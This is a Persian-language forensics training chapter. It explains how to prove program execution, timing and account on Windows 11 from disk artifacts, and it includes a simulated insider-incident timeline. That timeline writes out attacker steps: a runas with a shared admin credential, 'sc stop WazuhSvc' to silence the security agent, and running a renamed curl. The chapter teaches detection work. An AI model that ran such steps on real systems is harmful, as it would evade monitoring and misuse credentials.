# L2-02 : Windows forensics

> جست‌وجوی وب در نوشتن این فصل انجام شد (12 و 13 دسامبر 2026). فهرست منابع در بخش 10.3 و موارد نامطمئن در بخش 10.4 است.
> نسخه‌ها در این فصل : Windows 11 24H2 (build 26100) روی WS01 و WS02، Windows Server 2022 روی DC01، ابزارهای Eric Zimmerman نسخه‌ی 2026.11 (build ‏.NET 10؛ PECmd، AmcacheParser، AppCompatCacheParser، EvtxECmd، RECmd، JLECmd، SBECmd و SrumECmd روی 2026.11.0، MFTECmd و LECmd روی 2026.11.1)، Timeline Explorer از همان مجموعه، Sysmon 15.21 با schema 4.91، Wazuh 4.14.11، Security Onion 2.4.211، Proxmox VE 9.3، Ubuntu 24.04 با ntfs-3g روی SRV-LNX01، Windows PowerShell 5.1، Python 3.8 به بالا، MITRE ATT&CK v20.1.
> همه‌ی نمونه‌ها ساختگی‌اند : خروجی ابزارها، خط‌های CSV، event‌ها، hash‌ها، شماره‌ی MFT entry و نام فایل‌های Prefetch برای آموزش ساخته شده‌اند و از lab زنده گرفته نشده‌اند. با هم و با فصل‌های L1-03 و L2-01 سازگارند.
> ‏hash‌ها کوتاه‌شده‌اند. در خروجی واقعی SHA1 چهل کاراکتر و SHA256 شصت‌وچهار کاراکتر است.
> اسکریپت‌ها و rule‌ها در محیط نوشتن اجرا نشده‌اند. اولین اجرا در lab خودت تست واقعی آن‌هاست.
> زمان‌ها به UTC. ساعت همه‌ی host‌های lab روی UTC است (L1-03 بخش 3.6). وقت تهران UTC+03:30 است، بدون DST.
> تاریخ : دوشنبه 18 ژانویه 2027. حادثه‌ی INC-2027-002، ticket ‏T-2020. شش روز بعد از INC-2027-001 در L2-01.
> پیش‌نیاز : L1-03 (lab و as-built)، L2-01 (evidence log، chain of custody، order of volatility، نقش‌ها)، BASE-01 (Sysmon، audit policy، rule ‏renamed binary)، L1-05 (Zeek و Hunt در Security Onion). این فصل نصب lab را توضیح نمی‌دهد.
> ابزارهای تازه‌ای که این فصل به lab اضافه می‌کند : ابزارهای Eric Zimmerman و Timeline Explorer روی WS02، بسته‌ی ntfs-3g روی SRV-LNX01، یک دیسک یا storage جدا برای evidence روی Proxmox host با مسیر `/mnt/evidence`. حافظه را L2-03 تحلیل می‌کند، Velociraptor و plaso در L3-04 می‌آیند.
> فایل‌های همراه در پوشه‌ی `L2-02/` :
> `L2-02-pve-image-disk.sh`، `L2-02-collect-from-image.sh`، `L2-02-Collect-WinTriage.ps1`، `L2-02-Invoke-EZParse.ps1`، `L2-02-merge-timeline.py`، `L2-02-wazuh-rules.xml`، `L2-02-sigma-rules.yml`، `L2-02-wazuh-agent-only-future-events.xml`، `L2-02-execution-claims-template.md`.
> فرض‌های این فصل که خودم گرفتم : SID حساب `it.admin` ‏(`...-1151`) ساختگی است. سناریو یک حمله‌ی داخلی با credential مشترک است که در lab شبیه‌سازی می‌شود. هر جا رفتاری از ویندوز را مطمئن نبودم، در همان‌جا و در بخش 10.4 گفته‌ام.

## 1. هدف فصل

تا این‌جا جواب سؤال‌هایت را از SIEM می‌گرفتی.
در این فصل سؤال همان است، ولی SIEM جواب ندارد : Sysmon نیست، 4688 نیست، یا log پاک شده.
تنها چیزی که داری دیسک خود ماشین است.
یاد می‌گیری چطور از دیسک یک ماشین Windows ثابت کنی یک فایل اجرایی اجرا شده، کی، و در session کدام حساب، و هر ادعا را با چه سطح اطمینانی بنویسی.
در کار واقعی این همان لحظه‌ای است که مشتری می‌گوید «EDR نداریم، فقط یک لپ‌تاپ مشکوک داریم»، یا وکیل می‌پرسد «مطمئنی کارمند ما این برنامه را اجرا کرده؟».

## 2. مفاهیم

### 2.1 از یک مثال شروع کنیم : «در Shimcache نیست، پس اجرا نشده»

یک تحلیل‌گر triage collection یک لپ‌تاپ را می‌گیرد.
سؤال : آیا `tool.exe` روی این ماشین اجرا شده؟
در خروجی AppCompatCacheParser دنبالش می‌گردد. نیست.
در ticket می‌نویسد : «اثری از اجرا پیدا نشد». ticket بسته می‌شود.

دو هفته بعد همان ابزار روی سه ماشین دیگر پیدا می‌شود.
‏Prefetch همان لپ‌تاپ دو بار اجرا را نشان می‌دهد.
چرا Shimcache خالی بود؟
چون Shimcache در حافظه نگه داشته می‌شود و فقط موقع shutdown در registry نوشته می‌شود.
‏collection از ماشین روشن گرفته شده بود. نسخه‌ی روی دیسک مال shutdown قبلی بود.

این فصل حول همین اشتباه ساخته شده.
هر artifact یک چیز مشخص را ثابت می‌کند، یک چیز را ثابت نمی‌کند، و در یک شرایط مشخص اصلاً نوشته نمی‌شود.
اگر این سه را برای هر artifact ندانی، «پیدا نشد» را به‌جای «اتفاق نیفتاد» می‌فروشی.

### 2.2 سه سؤال، سه نوع شاهد

سؤال «آیا X اجرا شد، کی، با کدام کاربر» در واقع سه سؤال جداست.
هر artifact به بعضی از آن‌ها جواب می‌دهد، نه به همه.

| سؤال | شاهد قوی | شاهد ضعیف یا غیرمستقیم |
|---|---|---|
| وجود : فایل روی دیسک بود؟ | ‏$MFT، USN journal | ‏Amcache، Shimcache، LNK به فایل |
| اجرا : فایل اجرا شد؟ | ‏Prefetch، Sysmon 1 یا 4688، UserAssist، PCA | ‏Amcache، Shimcache، BAM، SRUM |
| زمان : کی؟ | ‏Prefetch (8 زمان آخر)، Sysmon 1 یا 4688، UserAssist، PCA | ‏BAM، USN (ساخت فایل .pf)، SRUM (بازه‌ی ساعتی) |
| کاربر : در session کدام حساب؟ | ‏Sysmon 1 یا 4688 با LogonId، UserAssist (در NTUSER.DAT همان کاربر)، BAM (زیر SID) | ‏SRUM (SID)، مسیر پروفایل در Prefetch، 4624 همان ساعت |

یک قاعده‌ی پایه : هیچ ادعایی را روی یک artifact تنها نبند.
وقتی دو artifact مستقل، با دو مکانیزم نوشتن جدا، یک چیز را بگویند، اطمینان بالا می‌رود.
‏Prefetch را سرویس Prefetcher در kernel و SysMain می‌نویسد. UserAssist را Explorer. PCA را سرویس PcaSvc. USN را خود NTFS.
اگر هر چهار یک زمان را نشان دهند، جعل همه‌شان کار ساده‌ای نیست.

یک قاعده‌ی دوم : «کاربر» در forensics یعنی حساب و session، نه آدم.
هیچ artifact ای نمی‌گوید چه کسی پشت صفحه‌کلید بود.
می‌گوید در session حساب `CORP\m.ahmadi`. بقیه کار مصاحبه، کارت ورود و دوربین است، نه دیسک.

```mermaid
flowchart LR
  Q["سؤال : BonusCalc.exe اجرا شد؟"] --> P["وجود<br/>MFT، USN، Amcache"]
  Q --> E["اجرا<br/>Prefetch، UserAssist، PCA، BAM"]
  Q --> T["زمان<br/>Prefetch، UserAssist، PCA، USN"]
  Q --> U["حساب<br/>UserAssist، BAM، SRUM، 4624"]
  P & E & T & U --> V["ادعا + سطح اطمینان + شاهد"]
```

### 2.3 ‏acquisition : image کامل یا triage collection

دو راه برای گرفتن داده‌ی دیسک داری.

| موضوع | ‏disk image | ‏triage collection |
|---|---|---|
| چه چیزی | کپی بیت به بیت کل دیسک، شامل فضای خالی | فقط فایل‌های مهم forensics : hive‌ها، Prefetch، event log، $MFT و... |
| حجم | برابر حجم دیسک، مثلا 64 GB یا 1 TB | معمولا 0.5 تا 5 GB |
| زمان | ساعت‌ها برای دیسک بزرگ | چند دقیقه |
| بازیابی فایل پاک‌شده | بله، از فضای خالی | نه، فقط آنچه در $MFT و $J مانده |
| روی ماشین روشن | فقط با ابزار live یا از hypervisor | معمولا روی ماشین روشن |
| کاربرد | حادثه‌ی جدی، احتمال دادگاه، نیاز به carving | ‏scope سریع، ده‌ها ماشین، سؤال مشخص |

در عمل اول triage می‌گیری تا سریع جواب بدهی. اگر لازم شد، image.
در lab ما image ارزان است، چون دیسک VM از snapshot ‏hypervisor خوانده می‌شود و ماشین را لمس نمی‌کند.

چند اصل که در هر دو راه ثابت است :

- ‏order of volatility (L2-01 بخش 2.10) : اول حافظه، بعد دیسک. هر ابزاری که روی ماشین روشن اجرا کنی، Prefetch و USN و event تازه می‌سازد.
- ‏hash : هر چیزی که جمع کردی، همان لحظه hash بگیر و در evidence log ثبت کن (L2-01 بخش 2.9).
- ‏write protection : منبع را فقط‌خواندنی باز کن. روی دیسک فیزیکی با write blocker سخت‌افزاری. روی VM با read-only در hypervisor. در لینوکس با `blockdev --setro`.
- روی کپی کار کن، نه روی evidence اصلی.
- همه‌ی ابزارها و نسخه‌هایشان را ثبت کن. خروجی ابزار با نسخه عوض می‌شود.

‏BitLocker : اگر دیسک رمزگذاری‌شده باشد، image خام بی‌فایده است مگر recovery key را داشته باشی.
روی ماشین روشن، volume باز است. پس triage collection از ماشین روشن داده‌ی رمزگشایی‌شده می‌دهد.
این یکی از دلیل‌های رایج برای این است که روی لپ‌تاپ‌ها اول live triage می‌گیرند.
قبل از هر image، وضعیت را ببین : `manage-bde -status C:`.
‏Windows 11 24H2 شرط‌های device encryption خودکار را سبک‌تر کرده. در lab ما WS01 با حساب محلی و دامنه ساخته شده و انتظار ندارم روشن باشد، ولی چک کن (بخش 10.4).

ابزارهای triage :

| ابزار | نوع | ‏license | نکته |
|---|---|---|---|
| ‏KAPE ‏(Kroll) | ‏target برای جمع‌آوری، module برای parse | نسخه‌ی رایگان فقط غیرتجاری : نهاد دولتی، استفاده‌ی شخصی و آموزشی. برای کار پولی با مشتری Enterprise License لازم است | استاندارد صنعت. در lab شخصی برای یادگیری مجاز است |
| ‏Velociraptor ‏offline collector | یک exe که artifact‌ها را با parser ‏NTFS خودش جمع می‌کند | ‏open source | جایگزین بی‌دردسر برای کار مشتری. در L3-04 |
| ‏L2-02-Collect-WinTriage.ps1 | ابزارهای داخلی Windows : VSS، robocopy، fsutil | بدون license | ‏$MFT و $J خام را نمی‌گیرد |
| ‏L2-02-collect-from-image.sh | ‏collection از image، روی لینوکس | بدون license | فقط وقتی image داری |

این تفاوت license برای تو که پروژه‌ی مستقل می‌خواهی مهم است. جزئیاتش در بخش 3.6.

### 2.4 ‏NTFS : ‏$MFT و USN journal

‏$MFT جدول همه‌ی فایل‌های volume است. هر فایل و پوشه یک record دارد، معمولا 1024 بایت.
در هر record دو مجموعه زمان هست که فرقشان را باید از بر باشی :

| ‏attribute | نام در MFTECmd | چه کسی عوضش می‌کند | قابل دستکاری با API معمولی |
|---|---|---|---|
| ‏$STANDARD_INFORMATION ‏(0x10) | ‏`Created0x10`، `LastModified0x10`، `LastRecordChange0x10`، `LastAccess0x10` | ‏Windows در هر تغییر. Explorer نشانش می‌دهد | بله، با `SetFileTime`. ابزارهای timestomp همین را عوض می‌کنند |
| ‏$FILE_NAME ‏(0x30) | ‏`Created0x30` و بقیه | ‏kernel، موقع ساخت، rename و move | نه با API معمولی |

چهار زمان هر کدام را MACB صدا می‌زنند : Modified، Accessed، Changed (یعنی تغییر record)، Born.

چند نکته که در کار واقعی اشتباه می‌شود :

- فایلی که از ZIP بیرون آمده، `LastModified0x10` قدیمی‌تر از `Created0x10` دارد. چون extractor زمان داخل ZIP را برمی‌گرداند. این timestomp نیست.
- زمان داخل ZIP دقت 2 ثانیه دارد و به وقت محلی ماشین سازنده است. پس کسر ثانیه‌اش صفر است. «کسر ثانیه‌ی صفر» به‌تنهایی نشانه‌ی دستکاری نیست.
- نشانه‌ی قوی‌تر timestomp : ‏`Created0x10` قبل از `Created0x30`. MFTECmd این را در ستون `SI<FN` علامت می‌زند.
- ‏LastAccess روی Windows همیشه به‌روز نمی‌شود. به آن تکیه نکن. منابع 2025 می‌گویند رفتار NTFS در 24H2 در rename، move و دسترسی نسبت به Windows 10 عوض شده (بخش 2.10).

‏record فایلِ پاک‌شده تا وقتی جایش را فایل تازه نگرفته، در $MFT می‌ماند با `InUse = False`.
برای همین نام، مسیر پدر، زمان‌ها و حتی Zone.Identifier فایل پاک‌شده را اغلب هنوز می‌بینی.

‏Zone.Identifier همان Mark of the Web است : یک alternate data stream کنار فایل دانلودی.
محتوایش مثلا `ZoneId=3` و `HostUrl` است. MFTECmd آن را در ستون `ZoneIdContents` می‌آورد.
‏ZoneId=3 یعنی Internet zone. نشان می‌دهد فایل از کجا آمده، نه این‌که اجرا شده.

‏USN journal در `$Extend\$UsnJrnl:$J` هر تغییر فایل را با زمان و دلیل ثبت می‌کند : `FileCreate`، `DataExtend`، `RenameOldName`، `RenameNewName`، `FileDelete`، `Close`.
اندازه‌اش محدود است و قدیمی‌ها را دور می‌ریزد. روی یک کلاینت پرکار ممکن است فقط چند روز را نگه دارد.
ارزش اصلی‌اش برای سؤال اجرا : ساخته شدن فایل Prefetch در `C:\Windows\Prefetch` با زمانی که USN خودش ثبت کرده.
یعنی یک شاهد مستقل برای زمان اولین اجرا، که ربطی به محتوای فایل .pf ندارد.

### 2.5 ‏registry hive‌ها

| ‏hive | مسیر روی دیسک | مال چه کسی | ‏artifact‌های این فصل |
|---|---|---|---|
| SYSTEM | `C:\Windows\System32\config\SYSTEM` | ماشین | ‏Shimcache ‏(AppCompatCache)، BAM، نام ماشین، time zone، ControlSet |
| SOFTWARE | `C:\Windows\System32\config\SOFTWARE` | ماشین | ‏ProfileList (SID به مسیر پروفایل)، نام کاربران برای SRUM |
| SAM | `C:\Windows\System32\config\SAM` | ماشین | حساب‌های محلی. hash password دارد : حساس |
| SECURITY | `C:\Windows\System32\config\SECURITY` | ماشین | ‏LSA secret‌ها و cached credential‌ها : حساس |
| ‏Amcache.hve | `C:\Windows\AppCompat\Programs\Amcache.hve` | ماشین | ‏Amcache |
| ‏NTUSER.DAT | `C:\Users\<user>\NTUSER.DAT` | یک کاربر | ‏UserAssist، RecentDocs، RunMRU، TypedPaths |
| ‏UsrClass.dat | `C:\Users\<user>\AppData\Local\Microsoft\Windows\UsrClass.dat` | یک کاربر | ‏ShellBags |

دو نکته‌ی عملی :

- ‏transaction log : کنار هر hive فایل‌های `.LOG1` و `.LOG2` هست. روی ماشین روشن، تغییرهای تازه اول در این‌ها نوشته می‌شوند و بعد به hive اصلی می‌رسند. hive ای که logهایش هنوز اعمال نشده «dirty» است. اگر فقط `NTUSER.DAT` را بدون `.LOG1` و `.LOG2` جمع کنی، ممکن است ساعت‌های آخر را نداشته باشی. ابزارهای Zimmerman ‏log‌ها را در حافظه اعمال می‌کنند، به شرط این‌که کنار hive باشند. سوییچ `--nl` این کار را خاموش می‌کند.
- ‏LastWrite : registry زمان را برای key نگه می‌دارد، نه برای هر value. زمان آخرین نوشتن یک key یعنی «یک چیزی در این key عوض شد»، نه «این value در این لحظه نوشته شد». UserAssist و BAM زمان خودشان را داخل داده‌ی value دارند. همان را بخوان.

### 2.6 ‏artifact‌های اجرا

#### Prefetch

مسیر : `C:\Windows\Prefetch\<EXE NAME>-<HASH>.pf`
چه کسی می‌نویسد : Prefetcher، برای این‌که اجرای بعدی سریع‌تر باشد. حدود 10 ثانیه بعد از شروع process فایل نوشته یا به‌روز می‌شود.
چه دارد : نام exe، تعداد اجرا، تا 8 زمان آخر اجرا (از Windows 8 به بعد)، volume و فهرست فایل‌ها و پوشه‌هایی که process در 10 ثانیه‌ی اول باز کرده.
‏hash نام فایل از مسیر exe ساخته می‌شود. یک exe از دو مسیر، دو فایل .pf با دو hash می‌سازد. برای hosting process‌هایی مثل `svchost.exe` و `rundll32.exe` خط فرمان هم در hash اثر دارد.
روی Windows 10 به بعد فایل فشرده است و PECmd خودش بازش می‌کند. طبق README نسخه‌ی 2026.11، build ‏.NET 10 این کار را روی هر سیستم‌عاملی انجام می‌دهد.
حداکثر 1024 فایل .pf. قدیمی‌ها بازنویسی می‌شوند.

ثابت می‌کند : exe ای با این نام از این مسیر اجرا شده، و زمان‌های آخر اجرا.
ثابت نمی‌کند : کدام کاربر. خط فرمان. موفقیت کار برنامه.
کجا نیست : روی Windows Server به‌طور پیش‌فرض خاموش است. روی کلاینت با `EnablePrefetcher` در registry قابل خاموش کردن است.
نسخه : فرمت Prefetch روی Windows 10 و 11 تا 23H2 نسخه‌ی 30 است. یک تحلیل جامعه گزارش کرده که روی build ‏26100 یعنی 24H2 نسخه‌ی 31 دیده شده. در changelog‌ای که خواندم ذکر صریح پشتیبانی PECmd از نسخه‌ی 31 ندیدم (بخش 10.4).

#### Amcache

مسیر : `C:\Windows\AppCompat\Programs\Amcache.hve`، یک hive با `.LOG1` و `.LOG2`.
چه دارد : در key ‏`Root\InventoryApplicationFile` برای هر فایل اجرایی مسیر کامل، SHA1، اندازه، نسخه، نام محصول، ناشر و LinkDate.
ستون مهم در AmcacheParser : `SHA1`. روی فایل‌های بزرگ‌تر از حدود 30 MB ‏SHA1 فقط روی بخش اول فایل حساب می‌شود.
زمان مهم : `FileKeyLastWriteTimestamp`. این زمان نوشتن key است، نه زمان اجرا.

ثابت می‌کند : فایل با این hash در این مسیر وجود داشته. hash هویت فایل را می‌دهد، حتی اگر فایل پاک شده باشد.
ثابت نمی‌کند : اجرا. فایل می‌تواند با inventory، نصب یا اسکن سازگاری وارد Amcache شود. Microsoft Incident Response هم توصیه می‌کند Amcache را شاهد وجود بدانی، نه اجرا.
ارزش ویژه : SHA1. فایل پاک شده، ولی هویتش مانده.

#### Shimcache ‏(AppCompatCache)

مسیر : `SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache`، value ‏`AppCompatCache`.
چه دارد : مسیر فایل و `$SI LastModified` همان فایل، به ترتیب. جدیدترین بالا.
مهم‌ترین رفتار : در حافظه نگه داشته می‌شود و موقع shutdown در registry نوشته می‌شود. روی ماشین روشن یا بعد از خاموش شدن ناگهانی، entry‌های session فعلی روی دیسک نیستند.
ستون `Executed` در AppCompatCacheParser : طبق README، روی Windows 10 و 11 از داده‌ی tag ‏0x100 خوانده می‌شود. منابع جامعه درباره‌ی معنای این flag روی Windows 10 به بعد هم‌نظر نیستند. آن را سرنخ بدان، نه اثبات.

ثابت می‌کند : فایل در این مسیر برای سیستم سازگاری «دیده شده».
ثابت نمی‌کند : زمان اجرا. زمانی که می‌بینی زمان تغییر فایل است. حتی اجرا را هم به‌تنهایی ثابت نمی‌کند.
ارزش ویژه : ترتیب entry‌ها، و این‌که فایل پاک‌شده هنوز آن‌جاست. در حافظه هم هست (L2-03).

#### ‏BAM ‏(Background Activity Moderator)

مسیر : `SYSTEM\CurrentControlSet\Services\bam\State\UserSettings\<SID>`. از Windows 10 1709.
چه دارد : برای هر کاربر، مسیر exe به شکل `\Device\HarddiskVolumeN\...` و یک FILETIME.
ثابت می‌کند : اجرا در session این SID، و یک زمان آخر.
محدودیت : منابع 2026 می‌گویند entry‌های برنامه‌های کلاسیک بعد از حدود 7 روز بی‌استفاده پاک می‌شوند و زمان ممکن است چند دقیقه با زمان واقعی فرق داشته باشد. هر دو از منبع دست‌دوم است.

#### ‏PCA ‏(Program Compatibility Assistant)، تازه در Windows 11 ‏22H2

مسیر : `C:\Windows\appcompat\pca\`، فایل‌های `PcaAppLaunchDic.txt`، `PcaGeneralDb0.txt` و `PcaGeneralDb1.txt`.
چه دارد : `PcaAppLaunchDic.txt` برای هر exe مسیر کامل و زمان UTC آخرین اجرا را دارد، جدا با `|`.
فقط اجرا از Explorer را ثبت می‌کند. اجرا از cmd یا PowerShell آن‌جا نیست.
ثابت می‌کند : اجرا از طریق Explorer، با زمان.
ثابت نمی‌کند : کاربر. اجرای بعدی از خط فرمان.
یک نکته‌ی عملی : منابع درباره‌ی encoding این فایل‌ها هم‌نظر نیستند (ANSI یا UTF-16). اسکریپت `L2-02-Invoke-EZParse.ps1` هر دو را تشخیص می‌دهد. ابزار Zimmerman برای PCA ندیدم.

#### SRUM

مسیر : `C:\Windows\System32\sru\SRUDB.dat`، یک پایگاه داده‌ی ESE.
چه دارد : مصرف منابع برای هر برنامه و هر کاربر، در بازه‌های حدودا یک‌ساعته : زمان CPU در foreground و background، بایت ارسالی و دریافتی شبکه.
زمان‌ها : `Timestamp` در خروجی SrumECmd زمان ثبت آن بازه است، نه زمان اجرا. داده حدود هر یک ساعت یا موقع shutdown از حافظه به دیسک می‌رود.
ثابت می‌کند : برنامه در این بازه فعال بود، در کدام SID، و چقدر داده رد و بدل کرد.
ثابت نمی‌کند : زمان دقیق. process خیلی کوتاه ممکن است اصلاً رکورد نداشته باشد.
‏SrumECmd فقط روی Windows کار می‌کند، چون از موتور ESE خود Windows استفاده می‌کند. hive ‏SOFTWARE را با `-r` بده تا نام کاربر را پر کند.
‏SRUDB.dat از ماشین روشن معمولا dirty است. اگر SrumECmd خطا داد، روی کپی با `esentutl /r sru /i` بازیابی کن (بخش 3.7).

#### UserAssist

مسیر : در NTUSER.DAT هر کاربر، `Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist\{GUID}\Count`.
دو GUID مهم : `{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}` برای exe‌ها و `{F4E57C4B-2036-45F0-A9AB-443BCFE33D9F}` برای shortcut‌ها.
نام value‌ها ROT13 شده‌اند. مسیر با GUID ‏known folder شروع می‌شود، مثلا `{374DE290-123F-4565-9164-39C4925E467B}` برای Downloads.
داده : تعداد اجرا، تعداد focus، مدت focus، و زمان آخرین اجرا.
ثابت می‌کند : این کاربر این برنامه را از Explorer (دابل‌کلیک، Start menu، taskbar) اجرا کرد، و آخرین بارش کی بود. چون در NTUSER.DAT همان کاربر است، حساب را مستقیم می‌دهد.
ثابت نمی‌کند : اجرا از خط فرمان، از service یا از scheduled task.

### 2.7 ‏artifact‌های دانستن فایل و پوشه

این‌ها اجرا را ثابت نمی‌کنند. نشان می‌دهند کاربر از یک فایل یا پوشه خبر داشته و آن را باز کرده.
در سؤال «کاربر» خیلی به کار می‌آیند.

| ‏artifact | مسیر | ابزار | چه می‌گوید |
|---|---|---|---|
| ‏LNK در Recent | `%APPDATA%\Microsoft\Windows\Recent\*.lnk` | LECmd | این کاربر این سند یا پوشه را باز کرد. زمان ساخت .lnk ≈ اولین باز کردن، زمان تغییرش ≈ آخرین باز کردن. زمان‌ها و حجم و volume serial و machine ID خود هدف هم داخلش هست |
| ‏Jump List | ‏`%APPDATA%\Microsoft\Windows\Recent\AutomaticDestinations\*.automaticDestinations-ms` و `CustomDestinations` | JLECmd | فهرست فایل‌های اخیر هر برنامه. نام فایل AppID برنامه است، مثلا `f01b4d95cf55d32a` برای Explorer ‏(Quick Access) |
| ‏ShellBags | ‏UsrClass.dat، `Local Settings\Software\Microsoft\Windows\Shell\BagMRU` و `Bags` | ‏SBECmd یا ShellBags Explorer | این کاربر این پوشه را در Explorer دید، حتی اگر پوشه الان پاک شده. شامل پوشه‌های داخل ZIP و درایو شبکه |

یک دام رایج : exe ای که اجرا می‌کنی در Recent ‏LNK نمی‌سازد. Recent برای سند و پوشه است.
پس «LNK ندارد» درباره‌ی اجرای exe هیچ چیز نمی‌گوید.

### 2.8 ‏event log برای forensics

‏event ID‌ها را در L1 یاد گرفتی. این‌جا نقششان در پرونده‌ی forensics مهم است :

| ‏event | ‏channel | نقش در سؤال «چه کسی، کی» |
|---|---|---|
| 4624 / 4634 / 4647 | Security | ‏session‌ها : چه حسابی از کی تا کی با چه LogonType روی ماشین بود. `TargetLogonId` کلید وصل کردن همه چیز به یک session است |
| 4648 | Security | ‏logon با credential صریح، مثلا `runas`. وقتی یک حساب کاری را با حساب دیگر انجام داده |
| 4800 / 4801 | Security | قفل و باز شدن صفحه. نیاز به subcategory ‏Other Logon/Logoff Events دارد |
| 4688 | Security | ‏process تازه، با command line اگر GPO روشن باشد (BASE-01) |
| ‏Sysmon 1 | Sysmon/Operational | ‏process تازه با `OriginalFileName`، hash، `LogonId` و `User` |
| 1102 / 104 | ‏Security / System | ‏log پاک شد. ‏1102 برای Security، 104 برای بقیه‌ی channel‌ها |
| 6005 / 6006 و Kernel-General 12 / 13 | System | ‏boot و shutdown. برای فهمیدن این‌که Shimcache روی دیسک مال کدام shutdown است |

‏EvtxECmd هر event را با map به ستون‌های ثابت می‌برد : `TimeCreated`، `EventId`، `Computer`، `UserName`، `RemoteHost`، `MapDescription`، `PayloadData1` تا `PayloadData6` و `ExecutableInfo`.
‏map‌ها را با `--sync` به‌روز کن. بدون map، event به ستون‌های عمومی می‌رود و خواندنش سخت است.

### 2.9 ماتریس : هر artifact چه چیزی را ثابت می‌کند

این جدول را در هر پرونده باز نگه دار.

| ‏artifact | اجرا؟ | زمان؟ | کاربر؟ | بعد از پاک شدن فایل می‌ماند؟ | روی ماشین روشن کامل است؟ |
|---|---|---|---|---|---|
| ‏Prefetch | بله | بله، تا 8 بار آخر | نه | بله | بله، با 10 ثانیه تأخیر |
| ‏Amcache | نه، فقط وجود | نه، زمان key | نه | بله | تقریبا، ‏log‌ها را بگیر |
| ‏Shimcache | نه به‌تنهایی | نه، زمان تغییر فایل | نه | بله | نه : تا shutdown در حافظه |
| ‏BAM | بله | بله، تقریبی | بله، SID | بله، تا حدود 7 روز | با ‏log‌های SYSTEM |
| ‏PCA | بله، فقط از Explorer | بله | نه | بله | بله |
| ‏SRUM | فعالیت در بازه | بازه‌ی ساعتی | بله، SID | بله | تا حدود یک ساعت عقب |
| ‏UserAssist | بله، فقط از Explorer | بله، آخرین بار | بله، از NTUSER | بله | با ‏log‌های NTUSER |
| ‏LNK / Jump List | نه، باز کردن سند یا پوشه | بله | بله، از پروفایل | بله | بله |
| ‏ShellBags | نه، دیدن پوشه | بله | بله، از UsrClass | بله | با ‏log‌های UsrClass |
| ‏$MFT | نه | زمان فایل | نه | معمولا، تا بازنویسی | بله |
| ‏USN journal | نه مستقیم. ساخت .pf شاهد غیرمستقیم است | بله | نه | بله، تا چرخش | بله |
| ‏Sysmon 1 / 4688 | بله | بله، دقیق | بله، با LogonId | بله، تا چرخش log | بله |

### 2.10 تفاوت نسخه‌های Windows

| موضوع | Windows 7 | Windows 8.1 | Windows 10 | ‏Windows 11 22H2 به بعد | ‏Windows 11 24H2 |
|---|---|---|---|---|---|
| ‏Prefetch | نسخه‌ی 23، 1 زمان، 128 فایل | نسخه‌ی 26، 8 زمان، 1024 فایل | نسخه‌ی 30، فشرده | نسخه‌ی 30 | گزارش نسخه‌ی 31 (تأییدنشده) |
| ‏Amcache | نیست. `RecentFileCache.bcf` | ‏Amcache.hve با فرمت قدیمی | ‏Inventory* با SHA1 | همان | همان |
| ‏Shimcache، flag اجرا | ‏insertion flag ‏0x2 | ‏insertion flag ‏0x2 | ‏tag ‏0x100، معنا محل بحث | همان | همان |
| ‏BAM | نیست | نیست | از 1709 | هست | هست |
| ‏PCA | نیست | نیست | نیست | هست | هست |
| ‏SRUM | نیست | هست | هست | هست | هست |
| ‏Timeline ‏(ActivitiesCache.db) | نیست | نیست | از 1803 | قابلیت حذف شده، فایل ممکن است بماند | همان |

دو تفاوت دیگر که نسخه‌ی سرور و کلاینت را جدا می‌کند :

- ‏Prefetch روی Windows Server به‌طور پیش‌فرض خاموش است. روی DC01 در lab ما نیست.
- ‏Recall فقط روی دستگاه‌های Copilot+ با NPU است و در build ‏enterprise پیش‌فرض خاموش. WS01 ‏VM است و Recall ندارد.

یک تفاوت که برای timeline مهم است : طبق یک تحلیل 2025 از Kaspersky، رفتار زمان‌های NTFS در 24H2 برای rename، move و copy با Windows 10 فرق دارد. من این را از خلاصه‌ی مقاله دارم، نه از تست خودم. قبل از این‌که در یک پرونده روی «زمان access» یا «زمان FN بعد از rename» حکم بدهی، در lab خودت تست کن.

### 2.11 ‏timeline

‏timeline یعنی همه‌ی زمان‌ها از همه‌ی artifact‌ها، در یک فهرست مرتب.
دو نوع داریم :

- ‏super timeline : همه‌ی زمان‌های دیسک. با plaso، میلیون‌ها ردیف. برای وقتی که نمی‌دانی دنبال چه هستی. در L3-04.
- ‏mini timeline : فقط artifact‌هایی که به سؤال تو مربوط‌اند، در یک بازه‌ی زمانی. چند صد ردیف. برای این فصل.

سه قاعده‌ی timeline :

1. همه به UTC. ابزارهای Zimmerman ‏UTC می‌نویسند. اگر ابزاری زمان محلی داد، تبدیل کن و در یادداشت بنویس.
2. معنای هر زمان در ستون جدا. «Amcache ‏09:03:42» بدون ستون معنا، در گزارش به «اجرا در 09:03:42» تبدیل می‌شود، که غلط است.
3. از یک لنگر شروع کن : یک رویداد با زمان مطمئن، مثلا یک event ‏Zeek یا 4624. بعد ±10 دقیقه دورش را بخوان.

```mermaid
flowchart LR
  A["لنگر : Zeek، PUT با curl<br/>09:05:52"] --> B["بازه‌ی ±60 دقیقه"]
  B --> C["EZ tools : CSV"]
  C --> D["L2-02-merge-timeline.py<br/>فیلتر بازه و کلمه"]
  D --> E["Timeline Explorer"]
  E --> F["ادعا + سطح اطمینان + شاهد"]
```

## 3. SOC in Action : از یک سکوت در SIEM تا timeline دیسک

### 3.0 داستان در یک نگاه

این بخش یک پرونده‌ی کامل است. بخش 4 همین پرونده را به یک جواب قابل دفاع تبدیل می‌کند.
اول داستان را از دید کسی بخوان که شبیه‌سازی را اجرا کرده. تحلیل‌گر این جدول را ندارد.

| زمان (UTC) | چه شد | چه کسی می‌بیند |
|---|---|---|
| 08:31:07 | ‏`m.ahmadi` روی کنسول WS01 ‏logon می‌کند | ‏Wazuh |
| 08:49:27 | ‏Edge فایل `Q4_Bonus_Tool.zip` را از `http://10.10.99.5:8080` دانلود می‌کند | ‏Zeek، دیسک |
| 08:50:12 | ‏Extract All در Explorer : `BonusCalc.exe` و `README.txt` | دیسک |
| 08:57:19 | در Run ‏(Win+R) : `runas /user:CORP\it.admin cmd` | ‏Wazuh، دیسک |
| 08:58:09 | در cmd با حساب it.admin : `sc stop WazuhSvc` | فقط دیسک |
| 08:58:11 | ‏agent ‏WS01 قطع می‌شود. آخرین event در SIEM | ‏Wazuh |
| 09:03:41 | دابل‌کلیک روی `BonusCalc.exe` در Explorer. curl بدون آرگومان، فقط پیام راهنما | فقط دیسک |
